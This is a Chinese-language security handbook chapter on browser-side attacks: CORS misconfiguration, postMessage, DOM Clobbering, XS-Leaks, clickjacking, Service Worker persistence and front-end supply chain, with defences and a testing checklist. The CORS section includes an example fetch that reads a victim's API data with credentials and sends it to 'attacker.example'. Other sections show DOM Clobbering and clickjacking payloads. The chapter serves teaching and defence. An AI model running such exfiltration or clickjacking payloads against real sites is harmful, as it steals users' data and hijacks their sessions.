客户端侧攻击
========================================

简介
----------------------------------------
浏览器是 Web 应用的信任边界。服务端的漏洞通常表现为“数据被非预期读取或修改”，而客户端侧的问题往往表现为“浏览器替攻击者完成了跨域操作”或“页面上的可信来源被替换”。

同源策略、CSP、Cookie 属性的基础内容已经在 XSS 章节说明，本章补充近年来在实战中出现频率更高的几类问题：跨域配置错误、跨窗口通信、跨站泄漏、点击劫持、Service Worker 持久化以及前端供应链。

CORS 配置错误
----------------------------------------
CORS 的价值在于“在默认拒绝的前提下，由服务端显式放行跨域读取”。它保护的是响应读取，因此配置错误意味着任意站点可以读取接口数据。

常见错误配置：

- 反射 ``Origin`` 头并且同时返回 ``Access-Control-Allow-Credentials: true``
- 允许 ``Origin: null``（沙箱 iframe、``file://``、``data:`` 均可构造 null）
- 信任所有子域，而某个子域存在子域接管或 XSS
- 用 ``startsWith`` / ``endsWith`` / 正则做白名单判断，可被 ``evilexample.com``、``example.com.evil.com`` 绕过
- 只校验前缀：``https://example.com`` 与 ``https://example.com.attacker.net``
- 预检通过了但实际请求又放宽，或 ``Access-Control-Allow-Methods`` 包含危险方法

利用示意（攻击者页面）：

::

    fetch("https://api.example.com/v1/me", {
      method: "GET",
      credentials: "include"
    })
    .then(r => r.text())
    .then(t => fetch("https://attacker.example/collect?d=" + encodeURIComponent(t)));

判断要点：只有在“允许凭据”的情况下，跨域读取才有实际危害；单纯放行 ``*`` 通常只影响公开接口，但仍可能泄露内部字段。

postMessage
----------------------------------------
``postMessage`` 是跨窗口通信的原语，风险来自两端：

- 发送端使用 ``targetOrigin: "*"``，消息内容（含令牌、用户信息）被任意窗口截获
- 接收端不校验 ``event.origin``，任意页面通过 iframe 或 window.open 注入消息
- 接收端把消息内容直接交给 ``eval``、``innerHTML``、``location``、``postMessage`` 二次转发
- 消息类型未做白名单，导致“内部消息”可被外部伪造触发

::

    // 危险写法
    window.addEventListener("message", function (e) {
        eval(e.data);            // 直接执行
        document.body.innerHTML = e.data;   // 直接插入
    });

    // 相对安全的写法
    window.addEventListener("message", function (e) {
        if (e.origin !== "https://app.example.com") return;
        if (e.data && e.data.type === "resize") { /* 白名单处理 */ }
    });

测试方法：在页面中 hook ``postMessage`` 与 ``message`` 事件，观察消息格式；构造恶意页面加载目标 iframe，向目标窗口发送篡改后的消息。

DOM Clobbering
----------------------------------------
DOM Clobbering 利用 HTML 中 ``id`` 与 ``name`` 会生成全局变量这一特性，覆盖脚本预期的变量，使逻辑分支被改变。

::

    <!-- 页面允许注入部分 HTML 时 -->
    <form id="config"><input name="apiBase" value="https://attacker.example"></form>
    <img name="CONFIG_ENDPOINT" src="https://attacker.example">

    <script>
      // 原本预期 CONFIG_ENDPOINT 来自配置对象
      if (window.CONFIG_ENDPOINT) { fetch(window.CONFIG_ENDPOINT); }
    </script>

常见影响：绕过前端校验、改写脚本加载地址、让第三方库取到错误 DOM 节点。缓解方式是使用 ``document.getElementById`` 与显式命名空间，配合严格的 HTML 净化与 CSP。

XS-Leaks
----------------------------------------
XS-Leaks（跨站泄漏）不依赖跨域读取响应内容，而是通过浏览器的“侧信道”推断状态，例如：

- 请求是否成功（onload / onerror、资源加载耗时）
- 响应是否命中缓存（``performance`` 计时、``Cache API``、frame 数量）
- 页面是否被嵌套（``window.length``、frame counting）
- 重定向与 COOP 行为差异
- 错误页与正常页的渲染差异（图片尺寸、滚动条）

典型场景：判断受害者是否登录某站点、是否属于某个组织、某条记录是否存在。这类问题单点危害有限，但与业务逻辑结合（例如探测管理员是否在线、是否存在某条订单）时价值很高。

防御依赖一组浏览器机制：

- ``Cross-Origin-Opener-Policy: same-origin``
- ``Cross-Origin-Resource-Policy: same-origin``（或 ``same-site``）
- ``Cross-Origin-Embedder-Policy: require-corp``
- ``Cache-Control: no-store`` 用于敏感页面
- 敏感接口使用 POST 并校验 CSRF 令牌，避免“可探测的 GET”

点击劫持
----------------------------------------
攻击者用透明 iframe 覆盖在诱导性页面上，使用户的点击落在目标站点的危险操作上。

- 基础利用：``<iframe src="https://target.example/settings" style="opacity:0.01">`` 叠加按钮
- 拖拽劫持：诱导用户把一段文本拖入隐藏 iframe 的输入框
- 双击劫持：快速双击导致选中内容被提交
- frame busting 绕过：``sandbox="allow-forms allow-scripts"``、``X-Frame-Options`` 大小写与多值处理缺陷

防御：

- ``Content-Security-Policy: frame-ancestors 'self'``\ （优先）
- ``X-Frame-Options: DENY``\ （兼容旧浏览器）
- 关键操作二次确认、验证码、CSRF 令牌
- 敏感操作页面禁止被嵌套（包括同站不同子域）

Service Worker 与缓存
----------------------------------------
Service Worker 一旦注册成功，可以拦截作用域内的全部请求，形成持久化能力：

- XSS 后注册 SW，即使用户离开页面仍能劫持后续请求
- 缓存投毒：把恶意响应写入 Cache Storage，后续正常访问读到被污染内容
- 通过 ``importScripts`` 加载第三方脚本，形成供应链入口
- SW 更新机制被滥用，长期维持控制

排查要点：检查 ``/sw.js``、``/service-worker.js`` 是否可控，注册作用域是否过宽，更新策略是否强制校验完整性。

客户端存储与凭据
----------------------------------------
- ``localStorage`` / ``sessionStorage``：任意 XSS 可直接读取，不适合存放长期令牌
- ``IndexedDB``：数据量大、易被忽略，可能残留敏感数据
- Cookie 属性：``HttpOnly``、``Secure``、``SameSite``、``__Host-`` 前缀、``Domain`` 过宽
- 前端加密：把密钥放在前端等于没有加密，只能提高逆向成本
- 自动填充与密码管理器：错误域名匹配会导致凭据泄露

前端供应链
----------------------------------------
- 第三方 CDN 脚本未加 SRI（``integrity``），CDN 被劫持即可执行任意代码
- npm 依赖投毒：typosquatting、依赖混淆、``postinstall`` 脚本
- 已废弃的 polyfill 服务被第三方接管
- 统计、客服、客服 SDK 拥有完整 DOM 权限，等同 XSS 能力
- 构建产物中的 sourcemap 泄露内部接口与注释

防御建议：固定版本与哈希、启用 SRI、限制第三方脚本的作用域、使用 CSP 的 ``script-src`` 白名单、定期审计依赖。

测试清单
----------------------------------------
- 检查所有响应头中的 CORS 配置，尝试 ``Origin: null`` 与子域变体
- 枚举页面中的 ``postMessage`` 收发点，构造跨窗口注入
- 尝试在可控注入点做 DOM Clobbering，观察前端逻辑变化
- 对敏感页面测试嵌套（``X-Frame-Options`` / ``frame-ancestors`` 缺失）
- 测试敏感接口是否可用 GET 触发、是否命中缓存、是否有可观测的时序差异
- 检查 Service Worker 注册路径与作用域
- 检查前端存储中的令牌与敏感数据
- 检查第三方脚本与依赖版本

参考链接
----------------------------------------
- `PortSwigger CORS <https://portswigger.net/web-security/cors>`_
- `PortSwigger Clickjacking <https://portswigger.net/web-security/clickjacking>`_
- `XS-Leaks Wiki <https://xsleaks.dev/>`_
- `OWASP DOM Clobbering Prevention <https://cheatsheetseries.owasp.org/>`_